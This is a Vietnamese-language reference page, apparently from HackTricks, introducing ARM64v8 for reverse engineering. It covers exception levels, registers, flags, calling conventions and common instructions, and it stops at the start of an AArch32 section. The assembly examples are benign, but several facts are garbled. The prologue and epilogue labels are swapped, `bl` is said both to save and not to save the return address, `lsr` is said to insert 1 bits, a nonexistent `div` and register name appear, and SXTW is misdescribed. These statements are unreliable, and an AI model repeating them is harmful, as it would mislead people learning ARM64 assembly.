# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Giới thiệu về ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Các mức ngoại lệ - EL (ARM64v8)**

Trong kiến trúc Armv8, các mức ngoại lệ (EL) xác định đặc quyền và môi trường thực thi. Kiến trúc này định nghĩa bốn mức, từ EL0 đến EL3, dù một hệ thống cụ thể không nhất thiết phải sử dụng mọi mức theo cách được mô tả trong ví dụ tổng quát. <sup>[[5]](#references)</sup>

1. **EL0 - Chế độ người dùng**:
   - Đây là mức có ít đặc quyền nhất, được dùng để thực thi mã ứng dụng thông thường.
   - Các ứng dụng chạy ở EL0 được cô lập với nhau và với phần mềm hệ thống, giúp tăng cường bảo mật và độ ổn định.
2. **EL1 - Chế độ nhân hệ điều hành**:
   - Hầu hết nhân hệ điều hành chạy ở mức này.
   - EL1 có nhiều đặc quyền hơn EL0 và có thể truy cập tài nguyên hệ thống, nhưng vẫn chịu một số hạn chế để đảm bảo tính toàn vẹn của hệ thống. Chuyển từ EL0 lên EL1 bằng lệnh SVC.
3. **EL2 - Chế độ siêu giám sát**:
   - Mức này được dùng cho ảo hóa. Siêu giám sát chạy ở EL2 có thể quản lý nhiều hệ điều hành (mỗi hệ điều hành chạy ở EL1 riêng) trên cùng phần cứng vật lý.
   - EL2 cung cấp các tính năng để cô lập và kiểm soát những môi trường được ảo hóa.
   - Do đó, các ứng dụng máy ảo như Parallels có thể dùng `hypervisor.framework` để tương tác với EL2 và chạy máy ảo mà không cần tiện ích mở rộng nhân.
   - Để chuyển từ EL1 lên EL2, sử dụng lệnh `HVC`.
4. **EL3 - Chế độ giám sát bảo mật**:
   - Đây là mức có nhiều đặc quyền nhất, thường được dùng cho khởi động an toàn và các môi trường thực thi đáng tin cậy.
   - EL3 có thể quản lý và kiểm soát quyền truy cập giữa trạng thái bảo mật và không bảo mật (chẳng hạn như khởi động an toàn, hệ điều hành đáng tin cậy, v.v.).
   - Khi giao diện này được triển khai, phần mềm yêu cầu chuyển sang trình giám sát bảo mật bằng lệnh `SMC` (Secure Monitor Call).
   - Các tài liệu cũ về bảo mật của Apple thường đề cập đến **Bảo vệ bản vá nhân (KPP)** cùng với cơ chế thực thi ở cấp trình giám sát có đặc quyền. Đây là bối cảnh lịch sử hữu ích, nhưng những khẳng định chung rằng Apple không còn dùng EL3 hoặc mọi nền tảng Apple đều triển khai KPP ở EL3 không thể áp dụng cho mọi thế hệ. Thay vào đó, tài liệu hiện tại của Apple mô tả các biện pháp bảo vệ như Bảo vệ tính toàn vẹn của nhân, Bảo vệ tính toàn vẹn của bộ đồng xử lý hệ thống, SPTM và TXM; hãy xác minh SoC và phiên bản hệ điều hành đang được phân tích. <sup>[[6]](#references)</sup>

Việc sử dụng các mức này tạo ra một cách thức có cấu trúc và an toàn để quản lý các khía cạnh khác nhau của hệ thống, từ ứng dụng người dùng đến phần mềm hệ thống có nhiều đặc quyền nhất. Cách tiếp cận của ARMv8 đối với các mức đặc quyền giúp cô lập hiệu quả các thành phần khác nhau của hệ thống, qua đó tăng cường tính bảo mật và độ vững chắc của hệ thống.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Các thanh ghi (ARM64v8)**

ARM64 có **31 thanh ghi đa dụng**, được đánh nhãn từ `x0` đến `x30`. Mỗi thanh ghi có thể lưu một giá trị **64 bit** (8 byte). Với các thao tác 32 bit, những thanh ghi này được gọi là `w0` đến `w30`. <sup>[[5]](#references)</sup>

1. **`x0`** đến **`x7`** - Các thanh ghi này thường được dùng làm thanh ghi tạm và để truyền tham số cho các chương trình con.
   - **`x0`** cũng chứa dữ liệu trả về của một hàm
2. **`x8`** - Trong nhân Linux, `x8` được dùng làm số hiệu lời gọi hệ thống cho lệnh `svc`. **Trên macOS, x16 được dùng!**
3. **`x9`** đến **`x15`** - Các thanh ghi tạm khác, thường dùng cho biến cục bộ.
4. **`x16`** và **`x17`** - **Thanh ghi gọi nội thủ tục**. Các thanh ghi tạm dùng cho giá trị tức thời. Chúng cũng được dùng cho các lời gọi hàm gián tiếp và các đoạn mã trung gian PLT (Bảng liên kết thủ tục).
   - **`x16`** được dùng làm **số hiệu lời gọi hệ thống** cho lệnh **`svc`** trên **macOS**.
5. **`x18`** - **Thanh ghi nền tảng**. Có thể dùng làm thanh ghi đa dụng, nhưng trên một số nền tảng, thanh ghi này được dành riêng cho các mục đích đặc thù của nền tảng: trỏ đến khối môi trường luồng hiện tại trên Windows hoặc trỏ đến **cấu trúc tác vụ đang thực thi trong nhân Linux**.
6. **`x19`** đến **`x28`** - Đây là các thanh ghi callee-saved. Hàm phải giữ nguyên các giá trị của những thanh ghi này cho hàm gọi nó, vì vậy chúng được lưu trên ngăn xếp và khôi phục trước khi quay lại hàm gọi.
7. **`x29`** - **Con trỏ khung** dùng để theo dõi khung ngăn xếp. Khi một khung ngăn xếp mới được tạo do có lời gọi hàm, thanh ghi **`x29`** sẽ được **lưu trên ngăn xếp** và địa chỉ con trỏ khung **mới** (địa chỉ **`sp`** ) được **lưu trong thanh ghi này**.
   - Thanh ghi này cũng có thể được dùng làm **thanh ghi đa dụng** , mặc dù thường được dùng để tham chiếu đến **các biến cục bộ**.
8. **`x30`** hoặc **`lr`**- **Thanh ghi liên kết** . Thanh ghi này giữ **địa chỉ trả về** khi lệnh `BL` (Rẽ nhánh có liên kết) hoặc `BLR` (Rẽ nhánh có liên kết đến thanh ghi) được thực thi bằng cách lưu giá trị **`pc`** vào thanh ghi này.
   - Nó cũng có thể được dùng như bất kỳ thanh ghi nào khác.
   - Nếu hàm hiện tại sắp gọi một hàm mới và do đó ghi đè `lr`, nó sẽ lưu thanh ghi này vào ngăn xếp ở đầu hàm. Đây là phần kết thúc hàm (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Lưu `fp` và `lr`, dành chỗ và lấy `fp` mới), rồi khôi phục thanh ghi ở cuối hàm. Đây là phần mở đầu hàm (`ldp x29, x30, [sp], #48; ret` -> Khôi phục `fp` và `lr` rồi trả về).
9. **`sp`** - **Con trỏ ngăn xếp**, dùng để theo dõi đỉnh ngăn xếp.
   - Giá trị **`sp`** luôn phải được giữ **căn chỉnh** theo ít nhất một **quadword** , nếu không có thể xảy ra ngoại lệ căn chỉnh.
10. **`pc`** - **Bộ đếm chương trình**, trỏ đến lệnh tiếp theo. Chỉ có thể cập nhật thanh ghi này thông qua việc phát sinh ngoại lệ, trả về từ ngoại lệ và các lệnh rẽ nhánh. Các lệnh thông thường duy nhất có thể đọc thanh ghi này là các lệnh rẽ nhánh có liên kết (BL, BLR), dùng để lưu địa chỉ **`pc`** vào **`lr`** (Thanh ghi liên kết).
11. **`xzr`** - **thanh ghi số 0**. Còn được gọi là **`wzr`** trong dạng thanh ghi **32** bit. Có thể dùng để lấy giá trị 0 một cách dễ dàng (thao tác phổ biến) hoặc thực hiện phép so sánh bằng **`subs`** , chẳng hạn như **`subs XZR, Xn, #10`** , trong đó dữ liệu kết quả không được lưu ở đâu cả (trong **`xzr`**).

Các thanh ghi **`Wn`** là phiên bản **32 bit** của thanh ghi **`Xn`** .

> [!TIP]
> Các thanh ghi từ X0 đến X18 là thanh ghi dễ biến đổi (volatile), nghĩa là các lời gọi hàm và ngắt có thể thay đổi giá trị của chúng. Tuy nhiên, các thanh ghi từ X19 đến X28 là thanh ghi không biến đổi (non-volatile), nghĩa là giá trị của chúng phải được bảo toàn qua các lời gọi hàm ("do hàm được gọi lưu lại").

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Thanh ghi SIMD và dấu phẩy động

Ngoài ra, còn có **32 thanh ghi dài 128 bit** có thể được dùng trong các phép toán SIMD (nhiều dữ liệu, một lệnh) được tối ưu hóa và để thực hiện các phép tính dấu phẩy động. Chúng được gọi là các thanh ghi Vn, mặc dù cũng có thể hoạt động ở dạng **64** bit, **32** bit, **16** bit và **8** bit; khi đó chúng được gọi lần lượt là **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** và **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Thanh ghi hệ thống

**Có hàng trăm thanh ghi hệ thống**, còn được gọi là thanh ghi mục đích đặc biệt (SPR), dùng để **giám sát** và **điều khiển** hoạt động của **bộ xử lý** .\
Chỉ có thể đọc hoặc thiết lập chúng bằng các lệnh đặc biệt chuyên dụng **`mrs`** và **`msr`**.

Các thanh ghi đặc biệt **`TPIDR_EL0`** và **`TPIDDR_EL0`** thường gặp khi phân tích ngược. Hậu tố `EL0` cho biết **mức ngoại lệ tối thiểu** mà từ đó có thể truy cập thanh ghi (trong trường hợp này, EL0 là mức ngoại lệ (đặc quyền) thông thường mà các chương trình thông thường chạy ở đó).\
Chúng thường được dùng để lưu **địa chỉ cơ sở của vùng lưu trữ cục bộ theo luồng** trong bộ nhớ. Thông thường, chương trình chạy ở EL0 có thể đọc và ghi thanh ghi thứ nhất, nhưng chỉ có thể đọc thanh ghi thứ hai từ EL0 và ghi từ EL1 (chẳng hạn như nhân hệ điều hành).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** chứa các trường trạng thái của bộ xử lý. Khi xảy ra ngoại lệ, trạng thái liên quan được lưu vào **`SPSR_ELx`**, trong đó `x` xác định mức ngoại lệ đang xử lý ngoại lệ đó, để có thể khôi phục trạng thái khi quay lại.\
Các trường có thể truy cập gồm:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Các cờ điều kiện **`N`**, **`Z`**, **`C`** và **`V`** :
  - **`N`** nghĩa là phép toán cho kết quả âm
  - **`Z`** nghĩa là phép toán cho kết quả bằng 0
  - **`C`** nghĩa là phép toán có phát sinh bit nhớ
  - **`V`** nghĩa là phép toán gây tràn số có dấu:
    - Tổng của hai số dương cho kết quả âm.
    - Tổng của hai số âm cho kết quả dương.
    - Trong phép trừ, khi lấy một số âm có giá trị tuyệt đối lớn trừ một số dương nhỏ hơn (hoặc ngược lại), kết quả không thể biểu diễn được trong phạm vi của độ rộng bit đã cho.
    - Rõ ràng, bộ xử lý không biết phép toán là có dấu hay không dấu, vì vậy nó sẽ kiểm tra các cờ C và V trong phép toán, rồi cho biết có xảy ra tràn số nhớ hay không trong trường hợp phép toán có dấu hoặc không dấu.

> [!WARNING]
> Không phải tất cả các lệnh đều cập nhật những cờ này. Một số lệnh như **`CMP`** hoặc **`TST`** có cập nhật, còn những lệnh khác có hậu tố s, chẳng hạn như **`ADDS`** , cũng cập nhật chúng.

- Cờ **độ rộng thanh ghi hiện tại (`nRW`)**: Nếu cờ này có giá trị 0, chương trình sẽ chạy ở trạng thái thực thi AArch64 sau khi được tiếp tục.
- **Mức ngoại lệ** hiện tại (**`EL`**): Một chương trình thông thường chạy ở EL0 sẽ có giá trị 0.
- Cờ **bước đơn** (**`SS`**): Trình gỡ lỗi dùng cờ này để thực thi từng bước bằng cách đặt cờ SS thành 1 trong **`SPSR_ELx`** thông qua một ngoại lệ. Chương trình sẽ chạy một bước rồi phát sinh ngoại lệ bước đơn.
- Cờ trạng thái **ngoại lệ bất hợp lệ** (**`IL`**): Cờ này dùng để đánh dấu trường hợp phần mềm có đặc quyền thực hiện chuyển mức ngoại lệ không hợp lệ. Khi đó, cờ được đặt thành 1 và bộ xử lý kích hoạt ngoại lệ trạng thái bất hợp lệ.
- Các cờ **`DAIF`** : Những cờ này cho phép chương trình có đặc quyền chặn có chọn lọc một số ngoại lệ bên ngoài.
  - Nếu **`A`** bằng 1, điều đó có nghĩa là các **lỗi hủy không đồng bộ** sẽ được kích hoạt. Bit **`I`** cấu hình việc phản hồi các **yêu cầu ngắt** từ phần cứng bên ngoài (IRQ). Còn bit F liên quan đến **yêu cầu ngắt nhanh** (FIR).
- Các cờ **chọn con trỏ ngăn xếp** (**`SPS`**): Các chương trình có đặc quyền chạy ở EL1 trở lên có thể chuyển đổi giữa việc dùng thanh ghi con trỏ ngăn xếp riêng và thanh ghi của mô hình người dùng (ví dụ: giữa `SP_EL1` và `EL0`). Việc chuyển đổi này được thực hiện bằng cách ghi vào thanh ghi đặc biệt **`SPSel`** . Không thể thực hiện việc này từ EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Quy ước gọi hàm (ARM64v8)**

Theo quy ước gọi hàm ARM64, **tám tham số đầu tiên** của một hàm được truyền qua các thanh ghi từ **`x0` đến `x7`**. Các tham số **bổ sung** được truyền qua **ngăn xếp**. Giá trị **trả về** được truyền lại qua thanh ghi **`x0`**, hoặc cả **`x1`** **nếu giá trị đó dài 128 bit**. Các thanh ghi **`x19`** đến **`x30`** và **`sp`** phải được **bảo toàn** qua các lần gọi hàm.

Khi đọc mã hợp ngữ của một hàm, hãy tìm **phần mở đầu và phần kết thúc của hàm**. **Phần mở đầu** thường bao gồm việc **lưu con trỏ khung (`x29`)**, **thiết lập** một **con trỏ khung mới** và **cấp phát không gian ngăn xếp**. **Phần kết thúc** thường bao gồm việc **khôi phục con trỏ khung đã lưu** và **trở về** từ hàm.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Quy ước gọi hàm trong Swift

Swift có **quy ước gọi hàm** riêng, có thể tìm thấy tại [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Các lệnh thường dùng (ARM64v8)**

Các lệnh ARM64 thường có **định dạng `opcode dst, src1, src2`**, trong đó **`opcode`** là **thao tác** cần thực hiện (chẳng hạn như `add`, `sub`, `mov`, v.v.), **`dst`** là thanh ghi **đích** nơi lưu kết quả, còn **`src1`** và **`src2`** là các thanh ghi **nguồn** . Ngoài ra, có thể dùng các giá trị tức thời thay cho thanh ghi nguồn.

- **`mov`**: **Chuyển** một giá trị từ **thanh ghi** này sang thanh ghi khác.
  - Ví dụ: `mov x0, x1` — Lệnh này chuyển giá trị từ `x1` sang `x0`.
- **`ldr`**: **Nạp** một giá trị từ **bộ nhớ** vào **thanh ghi**.
  - Ví dụ: `ldr x0, [x1]` — Lệnh này nạp một giá trị từ vị trí bộ nhớ được `x1` trỏ đến vào `x0`.
  - **Chế độ độ lệch**: Độ lệch tác động đến con trỏ gốc được chỉ định, chẳng hạn như:
    - `ldr x2, [x1, #8]`, lệnh này sẽ nạp vào x2 giá trị tại x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, lệnh này sẽ nạp vào x2 một phần tử từ mảng x0, tại vị trí x1 (chỉ mục) \* 4
  - **Chế độ lập chỉ mục trước**: Chế độ này thực hiện phép tính trên địa chỉ gốc, lấy kết quả rồi lưu địa chỉ gốc mới vào thanh ghi gốc.
    - `ldr x2, [x1, #8]!`, lệnh này sẽ nạp `x1 + 8` vào `x2` và lưu kết quả `x1 + 8` vào x1
    - `str lr, [sp, #-4]!`, Lưu thanh ghi liên kết vào sp và cập nhật thanh ghi sp
  - **Chế độ lập chỉ mục sau**: Tương tự chế độ trước, nhưng địa chỉ bộ nhớ được truy cập trước, sau đó độ lệch mới được tính và lưu lại.
    - `ldr x0, [x1], #8`, nạp `x1` vào `x0` và cập nhật x1 thành `x1 + 8`
  - **Định địa chỉ tương đối với PC**: Trong trường hợp này, địa chỉ cần nạp được tính tương đối với thanh ghi PC
    - `ldr x1, =_start`, Lệnh này sẽ nạp vào x1 địa chỉ bắt đầu của ký hiệu `_start` tính tương đối với PC hiện tại.
- **`str`**: **Lưu** một giá trị từ **thanh ghi** vào **bộ nhớ**.
  - Ví dụ: `str x0, [x1]` — Lệnh này lưu giá trị trong `x0` vào vị trí bộ nhớ được `x1` trỏ đến.
- **`ldp`**: **Nạp một cặp thanh ghi**. Lệnh này **nạp hai thanh ghi** từ các vị trí **bộ nhớ liên tiếp** . Địa chỉ bộ nhớ thường được tạo bằng cách cộng một độ lệch với giá trị trong một thanh ghi khác.
  - Ví dụ: `ldp x0, x1, [x2]` — Lệnh này nạp `x0` và `x1` lần lượt từ các vị trí bộ nhớ tại `x2` và `x2 + 8`.
- **`stp`**: **Lưu một cặp thanh ghi**. Lệnh này **lưu hai thanh ghi** vào các vị trí **bộ nhớ liên tiếp** . Địa chỉ bộ nhớ thường được tạo bằng cách cộng một độ lệch với giá trị trong một thanh ghi khác.
  - Ví dụ: `stp x0, x1, [sp]` — Lệnh này lưu `x0` và `x1` vào các vị trí bộ nhớ tại `sp` và `sp + 8`, tương ứng.
  - `stp x0, x1, [sp, #16]!` — Lệnh này lưu `x0` và `x1` vào các vị trí bộ nhớ tại `sp+16` và `sp + 24`, tương ứng, đồng thời cập nhật `sp` thành `sp+16`.
- **`add`**: **Cộng** giá trị của hai thanh ghi và lưu kết quả vào một thanh ghi.
  - Cú pháp: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Đích
    - Xn2 -> Toán hạng 1
    - Xn3 | #imm -> Toán hạng 2 (thanh ghi hoặc giá trị tức thời)
    - \[shift #N | RRX] -> Thực hiện phép dịch bit hoặc gọi RRX
  - Ví dụ: `add x0, x1, x2` — Lệnh này cộng các giá trị trong `x1` và `x2`, rồi lưu kết quả vào `x0`.
  - `add x5, x5, #1, lsl #12` — Lệnh này tương đương với 4096 (dịch trái 1 mười hai lần) -> 1 0000 0000 0000 0000
  - **`adds`** Thực hiện phép `add` và cập nhật các cờ
- **`sub`**: **Trừ** giá trị của hai thanh ghi và lưu kết quả vào một thanh ghi.
  - Xem **`add`** **cú pháp**.
  - Ví dụ: `sub x0, x1, x2` — Lệnh này lấy giá trị trong `x2` trừ khỏi `x1` rồi lưu kết quả vào `x0`.
  - **`subs`** Lệnh này giống sub nhưng cập nhật cờ
- **`mul`**: **Nhân** giá trị của **hai thanh ghi** và lưu kết quả vào một thanh ghi.
  - Ví dụ: `mul x0, x1, x2` — Lệnh này nhân các giá trị trong `x1` và `x2`, rồi lưu kết quả vào `x0`.
- **`div`**: **Chia** giá trị của một thanh ghi cho giá trị của thanh ghi khác và lưu kết quả vào một thanh ghi.
  - Ví dụ: `div x0, x1, x2` — Lệnh này chia giá trị trong `x1` cho `x2`, rồi lưu kết quả vào `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Dịch logic trái**: Thêm các bit 0 từ cuối vào, đẩy các bit còn lại về phía trước (nhân với 2 lũy thừa n)
  - **Dịch logic phải**: Thêm các bit 1 vào đầu, đẩy các bit còn lại về phía sau (chia cho 2 lũy thừa n theo số không dấu)
  - **Dịch số học phải**: Giống **`lsr`**, nhưng thay vì thêm các bit 0, nếu bit có trọng số cao nhất là 1 thì **các bit 1 sẽ được thêm vào** (chia cho 2 lũy thừa n theo số có dấu)
  - **Xoay phải**: Giống **`lsr`** , nhưng các bit bị loại khỏi bên phải sẽ được nối vào bên trái
  - **Xoay phải có mở rộng**: Giống **`ror`**, nhưng dùng cờ nhớ làm “bit có trọng số cao nhất”. Vì vậy, cờ nhớ được chuyển vào bit 31, còn bit bị loại được chuyển vào cờ nhớ.
- **`bfm`**: **Di chuyển trường bit**, các thao tác này **sao chép các bit `0...n`** từ một giá trị và đặt chúng vào các vị trí **`m..m+n`**. **`#s`** chỉ định vị trí **bit ngoài cùng bên trái** , còn **`#r`** chỉ định **lượng xoay phải**.
  - Di chuyển trường bit: `BFM Xd, Xn, #r`
  - Di chuyển trường bit có dấu: `SBFM Xd, Xn, #r, #s`
  - Di chuyển trường bit không dấu: `UBFM Xd, Xn, #r, #s`
- **Trích xuất và chèn trường bit:** Sao chép một trường bit từ một thanh ghi rồi chép nó sang thanh ghi khác.
  - **`BFI X1, X2, #3, #4`** Chèn 4 bit từ X2 vào X1, bắt đầu từ bit thứ 3
  - **`BFXIL X1, X2, #3, #4`** Trích xuất 4 bit từ bit thứ 3 của X2 rồi chép chúng vào X1
  - **`SBFIZ X1, X2, #3, #4`** Mở rộng dấu 4 bit từ X2 rồi chèn chúng vào X1, bắt đầu tại vị trí bit 3 và đặt các bit bên phải thành 0
  - **`SBFX X1, X2, #3, #4`** Trích xuất 4 bit bắt đầu từ bit 3 của X2, mở rộng dấu chúng rồi đặt kết quả vào X1
  - **`UBFIZ X1, X2, #3, #4`** Mở rộng 4 bit từ X2 bằng cách thêm các bit 0 rồi chèn chúng vào X1, bắt đầu tại vị trí bit 3 và đặt các bit bên phải thành 0
  - **`UBFX X1, X2, #3, #4`** Trích xuất 4 bit bắt đầu từ bit 3 của X2 rồi đặt kết quả đã mở rộng bằng 0 vào X1.
- **Mở rộng dấu lên X:** Mở rộng dấu của một giá trị (hoặc chỉ thêm các bit 0 trong phiên bản không dấu) để có thể thực hiện các phép toán với giá trị đó:
  - **`SXTB X1, W2`** Mở rộng dấu của một byte **từ W2 sang X1** (`W2` là một nửa của `X2`) để lấp đầy 64 bit
  - **`SXTH X1, W2`** Mở rộng dấu của một số 16 bit **từ W2 sang X1** để lấp đầy 64 bit
  - **`SXTW X1, W2`** Mở rộng dấu của một byte **từ W2 sang X1** để lấp đầy 64 bit
  - **`UXTB X1, W2`** Thêm các bit 0 (không dấu) vào một byte **từ W2 sang X1** để lấp đầy 64 bit
- **`extr`:** Trích xuất các bit từ một **cặp thanh ghi được nối với nhau** đã cho.
  - Ví dụ: `EXTR W3, W2, W1, #3` Thao tác này sẽ **nối W1+W2** , lấy các bit **từ bit 3 của W2 đến bit 3 của W1** rồi lưu vào W3.
- **`cmp`**: **So sánh** hai thanh ghi và đặt các cờ điều kiện. Đây là **bí danh của `subs`** , đặt thanh ghi đích thành thanh ghi zero. Hữu ích để kiểm tra xem `m == n` hay không.
  - Lệnh này hỗ trợ **cùng cú pháp với `subs`**
  - Ví dụ: `cmp x0, x1` — Lệnh này so sánh các giá trị trong `x0` và `x1`, rồi đặt các cờ điều kiện tương ứng.
- **`cmn`**: **So sánh toán hạng âm** . Trong trường hợp này, đây là **bí danh của `adds`** và hỗ trợ cùng cú pháp. Hữu ích khi biết nếu `m == -n`.
- **`ccmp`**: So sánh có điều kiện; phép so sánh chỉ được thực hiện nếu phép so sánh trước đó đúng và sẽ thiết lập cụ thể các bit nzcv.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> nếu x1 != x2 và x3 < x4, nhảy đến func
    - Điều này là do **`ccmp`** chỉ được thực thi nếu **`cmp` trước đó cho kết quả `NE`**; nếu không, các bit `nzcv` sẽ được đặt thành 0 (không thỏa mãn phép so sánh `blt`).
    - Cũng có thể dùng lệnh này dưới dạng `ccmn` (tương tự nhưng với số âm, như `cmp` và `cmn`).
- **`tst`**: Kiểm tra xem có giá trị nào trong phép so sánh cùng bằng 1 hay không (hoạt động như ANDS nhưng không lưu kết quả ở đâu). Lệnh này hữu ích để kiểm tra một thanh ghi với một giá trị và xem có bit nào trong thanh ghi được chỉ định bởi giá trị đó bằng 1 hay không.
  - Ví dụ: `tst X1, #7` Kiểm tra xem có bit nào trong 3 bit cuối của X1 bằng 1 hay không
- **`teq`**: Thực hiện phép XOR và loại bỏ kết quả
- **`b`**: Nhảy vô điều kiện
  - Ví dụ: `b myFunction`
  - Lưu ý rằng lệnh này không lưu địa chỉ trả về vào thanh ghi liên kết (không phù hợp để gọi các chương trình con cần quay trở lại).
- **`bl`**: **Nhảy** kèm liên kết, dùng để **gọi** một **chương trình con**. Lưu **địa chỉ trả về vào `x30`**.
  - Ví dụ: `bl myFunction` — Lệnh này gọi hàm `myFunction` và lưu địa chỉ trả về vào `x30`.
  - Lưu ý rằng lệnh này không lưu địa chỉ trả về vào thanh ghi liên kết (không phù hợp để gọi các chương trình con cần quay trở lại).
- **`blr`**: **Nhảy** kèm liên kết đến thanh ghi, dùng để **gọi** một **chương trình con** mà đích được **xác định** trong một **thanh ghi**. Lưu địa chỉ trả về vào `x30`. (Đây là
  - Ví dụ: `blr x1` — Lệnh này gọi hàm có địa chỉ nằm trong `x1` và lưu địa chỉ trả về vào `x30`.
- **`ret`**: **Trở về** từ **chương trình con**, thường sử dụng địa chỉ trong **`x30`**.
  - Ví dụ: `ret` — Lệnh này trở về từ chương trình con hiện tại bằng địa chỉ trả về trong `x30`.
- **`b.<cond>`**: Các lệnh nhảy có điều kiện
  - **`b.eq`**: **Nhảy nếu bằng nhau**, dựa trên lệnh `cmp` trước đó.
    - Ví dụ: `b.eq label` — Nếu lệnh `cmp` trước đó xác định hai giá trị bằng nhau, lệnh này sẽ nhảy đến `label`.
  - **`b.ne`**: **Nhảy nếu không bằng**. Lệnh này kiểm tra các cờ điều kiện (được thiết lập bởi lệnh so sánh trước đó) và nếu các giá trị được so sánh không bằng nhau, sẽ nhảy đến nhãn hoặc địa chỉ.
    - Ví dụ: Sau lệnh `cmp x0, x1`, `b.ne label` — Nếu các giá trị trong `x0` và `x1` không bằng nhau, lệnh này sẽ nhảy đến `label`.
- **`cbz`**: **So sánh và rẽ nhánh khi bằng 0**. Lệnh này so sánh một thanh ghi với 0; nếu chúng bằng nhau, chương trình sẽ rẽ nhánh đến một nhãn hoặc địa chỉ.
  - Ví dụ: `cbz x0, label` — Nếu giá trị trong `x0` bằng 0, lệnh này sẽ chuyển đến `label`.
- **`cbnz`**: **So sánh và rẽ nhánh khi khác 0**. Lệnh này so sánh một thanh ghi với 0; nếu chúng không bằng nhau, chương trình sẽ rẽ nhánh đến một nhãn hoặc địa chỉ.
  - Ví dụ: `cbnz x0, label` — Nếu giá trị trong `x0` khác 0, lệnh này sẽ chuyển đến `label`.
- **`tbnz`**: Kiểm tra bit và rẽ nhánh nếu bit khác 0
  - Ví dụ: `tbnz x0, #8, label`
- **`tbz`**: Kiểm tra bit và rẽ nhánh nếu bit bằng 0
  - Ví dụ: `tbz x0, #8, label`
- **Các phép toán chọn có điều kiện**: Hành vi của các phép toán này thay đổi tùy theo các bit điều kiện.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Nếu đúng, X0 = X1; nếu sai, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Nếu đúng, Xd = Xn; nếu sai, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Nếu đúng, Xd = Xn + 1; nếu sai, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Nếu đúng, Xd = Xn; nếu sai, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Nếu đúng, Xd = NOT(Xn); nếu sai, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Nếu đúng, Xd = Xn; nếu sai, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Nếu đúng, Xd = - Xn; nếu sai, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Nếu đúng, Xd = 1; nếu sai, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Nếu đúng, Xd = \<toàn bộ là 1>, nếu sai, Xd = 0
- **`adrp`**: Tính **địa chỉ trang của một ký hiệu** và lưu vào một thanh ghi.
  - Ví dụ: `adrp x0, symbol` — Lệnh này tính địa chỉ trang của `symbol` và lưu vào `x0`.
- **`ldrsw`**: **Nạp** giá trị có dấu **32 bit** từ bộ nhớ và **mở rộng dấu lên 64** bit. Lệnh này thường được dùng trong các trường hợp SWITCH.
  - Ví dụ: `ldrsw x0, [x1]` — Lệnh này nạp giá trị có dấu 32 bit từ vị trí bộ nhớ được trỏ đến bởi `x1`, mở rộng dấu lên 64 bit rồi lưu vào `x0`.
- **`stur`**: **Lưu giá trị của một thanh ghi vào vị trí bộ nhớ**, sử dụng độ lệch tính từ một thanh ghi khác.
  - Ví dụ: `stur x0, [x1, #4]` — Lệnh này lưu giá trị trong `x0` vào địa chỉ bộ nhớ lớn hơn địa chỉ hiện có trong `x1` 4 byte.
- **`svc`** : Thực hiện một **lệnh gọi hệ thống**. Tên này là viết tắt của "Supervisor Call". Khi bộ xử lý thực thi lệnh này, nó **chuyển từ chế độ người dùng sang chế độ nhân** và nhảy đến một vị trí cụ thể trong bộ nhớ, nơi chứa mã **xử lý lệnh gọi hệ thống của nhân** .

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Phần mở đầu hàm**

1. **Lưu thanh ghi liên kết và con trỏ khung vào ngăn xếp**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

2. **Thiết lập con trỏ khung mới**: `mov x29, sp` (thiết lập con trỏ khung mới cho hàm hiện tại)
3. **Cấp phát chỗ trên ngăn xếp cho các biến cục bộ** (nếu cần): `sub sp, sp, <size>` (trong đó `<size>` là số byte cần thiết)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Phần kết thúc hàm**

1. **Thu hồi chỗ của các biến cục bộ (nếu đã cấp phát)**: `add sp, sp, <size>`
2. **Khôi phục thanh ghi liên kết và con trỏ khung**:

```armasm
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer
```

3. **Trả về**: `ret` (trả quyền điều khiển về hàm gọi bằng địa chỉ trong thanh ghi liên kết)

## <span class="translation-source-anchor" id="arm-common-memory-protections"></span>Các cơ chế bảo vệ bộ nhớ phổ biến trên ARM

{{#ref}}
../../../binary-exploitation/ios-exploiting/README.md
{{#endref}}

## <span class="translation-source-anchor" id="aarch32-execution-state"></span>Trạng thái thực thi AARCH32

Armv8-A hỗ trợ thực thi các chương trình 32 bit. **AArch32** có thể chạy với một trong **hai tập lệnh**: **`A32`** và **`T32`** , và có thể chuyển đổi qua lại giữa chúng thông qua **`interworking`**.\
